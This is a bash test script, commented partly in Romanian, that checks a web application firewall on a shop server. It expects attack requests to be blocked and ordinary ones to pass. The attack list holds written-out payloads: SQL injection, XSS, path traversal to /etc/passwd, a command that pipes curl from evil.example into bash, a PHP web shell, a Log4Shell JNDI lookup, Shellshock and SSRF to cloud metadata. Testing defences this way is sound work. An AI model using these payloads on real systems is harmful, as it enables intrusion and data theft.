#!/bin/bash
# The web filter against a running web server: attacks must get 403, ordinary
# requests must not.   waf-test.sh http://shop.test:8080 [ip]
# With an address, the name does not need to exist in DNS. The requests come
# from this machine, which the protection may block after a few: put it on
# the allow list first (Protecție → Lista albă).
# A static page answers a POST without waiting for its body: use a PHP site.
set -uo pipefail
B="${1:?adresa site-ului}"; HP="${B#*://}"; P="${HP##*:}"; [[ $P == "$HP" ]] && { P=80; [[ $B == https* ]] && P=443; }
C=(curl -k -s -o /dev/null -m 20 -w '%{http_code}' -A 'Mozilla/5.0 (X11; Linux x86_64; rv:145.0) Gecko/20100101 Firefox/145.0' -H 'Accept: */*')
[[ -n "${2:-}" ]] && C+=(--connect-to "::$2:$P")
bad=0 n=0
t() { # blocked|open, name, curl arguments...
  local want="$1" name="$2" got; shift 2
  got="$("${C[@]}" "$@")"; n=$((n + 1))
  # The web server refuses some by itself with 400.
  if [[ $want == blocked && ($got == 403 || $got == 400) || $want == open && $got != 403 && $got != 000 ]]; then return; fi
  bad=$((bad + 1)); echo "GREȘIT ($got, așteptat: $want): $name"
}
J=(-H 'Content-Type: application/json')
t blocked "SQLi în adresă" "$B/?id=1%27%20or%20%271%27=%271"
t blocked "SQLi union în formular" "$B/" --data-urlencode "id=-1 union select user_login,user_pass from wp_users"
t blocked "SQLi oarbă" "$B/" --data-urlencode "id=1 and sleep(5)"
t blocked "SQLi în JSON" "$B/" "${J[@]}" -d '{"filter":{"id":"1'"'"' or 1=1 -- -"}}'
t blocked "SQLi în cookie" "$B/" -b "track=1'%20union%20select%20password%20from%20users--"
t blocked "SQLi codificat dublu" "$B/" --data "id=1%2527%2520or%25201%253D1--+-"
t blocked "XSS script" "$B/" --data-urlencode "q=<script>alert(document.cookie)</script>"
t blocked "XSS eveniment" "$B/" --data-urlencode "q=\"><img src=x onerror=alert(1)>"
t blocked "XSS svg în adresă" "$B/?s=%3Csvg/onload=alert(1)%3E"
t blocked "XSS javascript:" "$B/" --data-urlencode "u=<a href=\"javascript:alert(1)\">x</a>"
t blocked "XSS în JSON" "$B/" "${J[@]}" -d '{"name":"<img src=x onerror=alert(1)>"}'
t blocked "Path traversal" "$B/?file=../../../../etc/passwd"
t blocked "Path traversal codificat" "$B/?file=..%252f..%252f..%252fetc%252fpasswd"
t blocked "Comandă Linux" "$B/" --data-urlencode "host=8.8.8.8; cat /etc/passwd"
t blocked "Comandă inversă" "$B/" --data-urlencode "x=\$(curl http://evil.example/x.sh|bash)"
t blocked "PHP injectat" "$B/" --data-urlencode "x=<?php system(\$_GET['c']); ?>"
t blocked "PHP php://" "$B/?page=php://filter/convert.base64-encode/resource=index"
t blocked "Includere din afară" "$B/?page=http://203.0.113.9/shell.txt?"
t blocked "Log4Shell" "$B/" -H 'X-Api-Version: ${jndi:ldap://evil.example/a}'
t blocked "Shellshock" "$B/" -H 'Referer: () { :;}; /bin/bash -c "id"'
t blocked "SSRF la metadate" "$B/?url=http://169.254.169.254/latest/meta-data/"
t blocked "Unealtă de scanare" "$B/?x=1" -A 'Nikto/2.5'
t blocked "Încărcare .php" "$B/" -F 'f=@/dev/null;filename=shell.php'
t blocked "Formular umplut ca să ascundă atacul" "$B/" --data-binary @<(printf 'a='; head -c 1200000 /dev/zero | tr '\0' a; printf '&id=1%%27 or 1=1-- -')

t open "Pagina principală" "$B/"
t open "Căutare cu diacritice" "$B/?s=pantofi+b%C4%83rba%C8%9Bi+m%C4%83rimea+42"
t open "Mesaj de contact" "$B/" --data-urlencode "name=Ion O'Brien" --data-urlencode "mesaj=Bună ziua! Aș dori o ofertă pentru 10 buc. (roșu & negru), la preț < 100 lei. Select the best option from the list, vă rog; union de drept."
t open "Mesaj cu link" "$B/" --data-urlencode "mesaj=Vezi https://exemplu.md/produse?id=5&cat=2 și scrie-mi la ion@exemplu.md"
t open "Parolă complicată" "$B/" --data-urlencode "password=Xy#9!k&Zq_2(a)*"
t open "JSON obișnuit" "$B/" "${J[@]}" -d '{"items":[{"id":5,"qty":2,"note":"fără ceapă"}],"total":12.5}'
t open "PUT" "$B/" -X PUT "${J[@]}" -d '{"a":1}'
t open "DELETE" "$B/" -X DELETE
t open "Webhook XML" "$B/" -H 'Content-Type: text/xml' -d '<?xml version="1.0"?><order id="5"><name lang="ro">Ion</name></order>'
t open "sendBeacon" "$B/" -H 'Content-Type: text/plain;charset=UTF-8' -d 'event=click'
t open "Tip de conținut propriu" "$B/" -H 'Content-Type: application/vnd.firma.v1+json' -d '{"a":1}'
t open "Încărcare imagine" "$B/" -F 'titlu=Poza mea' -F 'f=@/dev/null;filename=Poză vacanță (1).jpg;type=image/jpeg'
t open "Parametri de reclame" "$B/?utm_source=facebook&utm_medium=cpc&fbclid=IwAR0_abc-DEF123&gclid=Cj0KCQiA"
t open "Cookie-uri de statistică" "$B/" -b '_ga=GA1.2.123456789.1700000000; _fbp=fb.1.1700000000000.123; cookieyes-consent={consentid:abc,consent:yes,action:yes}'
# As set by AdSense on a real site after "Accept".
FC='%5Bnull%2Cnull%2Cnull%2Cnull%2Cnull%2Cnull%2C%5B%5B32%2C%22%5B%5C%2258e084c8-4320-4066-b4f3-2f99c0365eb2%5C%22%2C%5B1798895903%2C941000000%5D%5D%22%5D%5D%5D'
t open "Cookie-uri AdSense" "$B/" -b "FCCDCF=$FC; FCNEC=%5B%5B%22AKsRol9m4PyFOa0z7-K7CzUWGRBdFN3oDxWG3LWxgrU5rOL0tJGda4H4n5tlF2gtp0HQxVPcBHZio8HkyXq9Yg-UuUKCW4-www%3D%3D%22%5D%5D; __gads=ID=35b68fdf3abf5918:T=1798895904:RT=1798895904:S=ALNI_MbFCSOi0IByq_9gU6ZR_SAfTI0KUA"
t blocked "SQLi în cookie lângă cele AdSense" "$B/" -b "FCCDCF=$FC; track=1'%20union%20select%20password%20from%20users--"
t blocked "SQLi în formular cu cookie-uri AdSense" "$B/" -b "FCCDCF=$FC" --data-urlencode "id=-1 union select user_login,user_pass from wp_users"
t blocked "JSON ca SQLi în alt cookie" "$B/" -b "track=$FC"
t open "Client fără browser" "$B/" -A 'curl/8.5.0'
t open "Plată (Stripe)" "$B/" -A 'Stripe/1.0 (+https://stripe.com/docs/webhooks)' "${J[@]}" -d '{"id":"evt_1","object":"event","type":"checkout.session.completed","data":{"object":{"url":"https://checkout.stripe.com/c/pay/cs_1"}}}'
t open "HTTP/2 sau 1.1" "$B/?p=1" --http2
echo "$((n - bad)) din $n corecte"; [[ $bad == 0 ]]
